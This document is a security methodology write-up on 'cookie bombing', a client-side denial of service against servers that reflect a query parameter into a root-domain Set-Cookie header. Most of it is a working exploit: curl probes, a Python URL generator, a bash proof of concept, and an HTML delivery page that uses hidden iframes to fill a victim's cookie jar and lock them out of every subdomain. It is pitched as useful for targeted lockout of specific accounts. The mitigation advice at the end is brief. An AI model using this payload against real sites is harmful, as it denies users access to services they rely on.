# Cookie Bombing — Client-Side Denial of Service via Reflected Cookie Parameters

## Overview

Cookie bombing is client-side DoS where attacker causes victim's browser to accumulate oversized cookies on target domain, causing server to reject all subsequent requests with 400 Bad Request. Requires server endpoint that reflects query parameter value directly into `Set-Cookie`. When cookie `Domain` scope is root domain (`.target.example.com`), attack cascades to all subdomains, making entire application inaccessible until victim manually clears cookies.

## Indicators of Vulnerability

- GET/POST parameter value appears verbatim in `Set-Cookie` response header
- Cookie `Domain` attribute is root domain (`.target.example.com`), not specific subdomain
- No server-side validation or length cap on parameter before writing to cookie value
- Parameter undocumented or not visible in UI (discoverable via param brute-forcing)
- Server returns 400 when `Cookie` request header exceeds its size limit

## Exploitation Methodology

1. **Discover reflected cookie parameters using Caido ParamFinder plugin**

   Right-click target request → "Guess GET parameters" → look for responses adding `Set-Cookie` whose value matches fuzzed input.

2. **Confirm reflection behaviour**

   ```bash
   curl -v "https://target.example.com/?reflected_param=CANARY_VALUE" 2>&1 | grep -i set-cookie
   # Expected: Set-Cookie: reflected_param=CANARY_VALUE; Domain=.target.example.com; Path=/
   ```

3. **Test large value reflection**

   ```bash
   curl -v "https://target.example.com/?reflected_param=$(python3 -c 'print("A"*4000)')" 2>&1 | grep -i set-cookie
   ```

4. **Bomb cookie jar — set many large cookies**

   Browsers allow ~4 KB per cookie and ~50–80 cookies per domain. Saturating both fills `Cookie` header beyond most server limits (~8 KB total).

   ```python
   # cookie_bomb.py — generates URLs that fill the victim's cookie jar
   TARGET = "https://target.example.com/"
   PARAM   = "reflected_param"
   VALUE   = "A" * 4000
   COUNT   = 20

   for i in range(COUNT):
       url = f"{TARGET}?{PARAM}_{i}={VALUE}"
       print(url)
   ```

5. **Trigger DoS — confirm server rejects bloated Cookie header**

   ```bash
   COOKIES=$(python3 -c '
   pairs = [f"reflected_param_{i}=" + "A"*4000 for i in range(20)]
   print("; ".join(pairs))
   ')
   curl -v -H "Cookie: $COOKIES" "https://target.example.com/" 2>&1 | head -20
   # Expected: HTTP/1.1 400 Bad Request (or 431 Request Header Fields Too Large)
   ```

6. **Verify cascade to subdomains**

   ```bash
   curl -v -H "Cookie: $COOKIES" "https://admin.target.example.com/" 2>&1 | head -5
   # Same 400 confirms domain-wide impact
   ```

## Example Requests and Responses

### Reflection probe

```http
GET /?reflected_param=CANARY_VALUE HTTP/1.1
Host: target.example.com
```

```http
HTTP/1.1 200 OK
Set-Cookie: reflected_param=CANARY_VALUE; Domain=.target.example.com; Path=/
```

### One large cookie being set

```http
GET /?reflected_param_0=AAAA[...4000 chars...]AAAA HTTP/1.1
Host: target.example.com
```

```http
HTTP/1.1 200 OK
Set-Cookie: reflected_param_0=AAAA[...]AAAA; Domain=.target.example.com; Path=/
```

### Victim's request after cookie bombing

```http
GET / HTTP/1.1
Host: target.example.com
Cookie: reflected_param_0=AAAA[4000]AAAA; reflected_param_1=AAAA[4000]AAAA; [...20 cookies ~80 KB...]
```

```http
HTTP/1.1 400 Bad Request
```

## Validation and Impact Demonstration

**CONFIRM**

```bash
curl -si "https://target.example.com/?reflected_param=PROBE123" | grep -i "set-cookie"
# Must show: Set-Cookie: reflected_param=PROBE123; Domain=.target.example.com
```

**EXPLOIT**

```python
# deliver_bomb.py — HTML page that sets 20 oversized cookies via iframes then redirects
TARGET = "https://target.example.com/"
PARAM  = "reflected_param"
VALUE  = "A" * 4000
COUNT  = 20

urls = [f"{TARGET}?{PARAM}_{i}={VALUE}" for i in range(COUNT)]

html_parts = ['<html><body>']
for url in urls:
    html_parts.append(f'<iframe src="{url}" width="0" height="0"></iframe>')
html_parts.append(f'<script>setTimeout(()=>location.href="{TARGET}",3000)</script>')
html_parts.append('</body></html>')

print('\n'.join(html_parts))
```

```bash
python3 deliver_bomb.py > bomb.html
# Host bomb.html, send URL to test account; after ~3 seconds should display 400
```

**POC**

```bash
# Clean state
curl -c /tmp/clean_cookies.txt -si "https://target.example.com/" | head -5

# Set cookies
for i in $(seq 0 19); do
  curl -b /tmp/bomb_cookies.txt -c /tmp/bomb_cookies.txt -si \
    "https://target.example.com/?reflected_param_${i}=$(python3 -c 'print("A"*4000)')" \
    > /dev/null
done

# Confirm DoS
curl -b /tmp/bomb_cookies.txt -si "https://target.example.com/" | head -5
# Expected: HTTP/1.1 400

# Confirm subdomain cascade
curl -b /tmp/bomb_cookies.txt -si "https://admin.target.example.com/" | head -5
# Expected: HTTP/1.1 400
```

## Key Takeaways

- Cookie bombing exploitable whenever server reflects user-controlled param into `Set-Cookie` without length validation. Caido ParamFinder is primary discovery tool.
- `Domain=.target.example.com` (leading dot = wildcard) makes attack domain-wide — every subdomain impacted.
- Browsers enforce ~4 KB per-cookie and ~50–80 per-domain limits; saturating either pushes `Cookie` header beyond server limits (~8–16 KB).
- Persistent for victim's browser session — standard page refresh doesn't help; must manually clear cookies.
- Deliverable remotely via crafted link or page — effective for targeted lockout of specific accounts.
- Mitigation: cap parameter length before writing to `Set-Cookie`; reject inbound requests with `Cookie` header above configured limit; avoid using GET params to control persistent cookie state.
